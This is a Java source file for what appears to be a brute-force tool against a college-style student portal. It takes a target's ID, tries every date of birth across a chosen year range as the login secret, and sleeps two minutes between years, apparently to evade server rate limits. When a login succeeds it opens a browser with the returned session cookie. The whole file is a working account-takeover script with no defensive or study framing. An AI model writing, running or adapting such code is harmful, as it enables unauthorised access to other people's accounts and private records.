package justtest;

import java.util.Scanner;

public class App {
    public static void main(String[] args) throws InterruptedException {
        System.out.println("\n\n\nenter your id\n exp BCA/24/0001\n");
        Scanner sc = new Scanner(System.in);
        String username = sc.next();

        int startYear = 2000;
        int endYear = 2010;

        setYear checkYear = new setYear();
        
        if(checkYear.isyear()){  
            System.out.println("\nenter start year->");
            startYear = sc.nextInt();
            System.out.println("\nenter last year->");
            endYear = sc.nextInt();
        }
        
        sc.close();


         String dateofbirth = "01/01/"+startYear;

        int date = 01;
        int month = 01;
        int year = startYear;

        checker checking = new checker();
        String cookie = null;
        while(true) {
            
            cookie = checking.check(username, dateofbirth);
            if(cookie == null){

                if(date <=30){
                    date++;
                    dateofbirth = String.format("%02d", date)+"/"+String.format("%02d", month)+"/"+year;

                } else if (month <12) {
                    month++;
                    dateofbirth = String.format("%02d", date)+"/"+String.format("%02d", month)+"/"+year;
                    date = 0;
                }
                else  {
                    if(year < endYear){
                        System.out.println("\n\nstop for 2 minutes for server reset");
                        Thread.sleep(120000);
                        year++;
                        dateofbirth = String.format("%02d", date)+"/"+String.format("%02d", month)+"/"+year;
                        date = 0;
                        month = 1;
                    }
                    else {
                        System.out.println(username+" did not work");
                        break;
                    }
                }

                    
            }
            else{
                System.out.println("Opening browser...");

                OpenWithCookie ob = new OpenWithCookie();
                ob.redirect(cookie);

                break;
            }
        }
    }
}
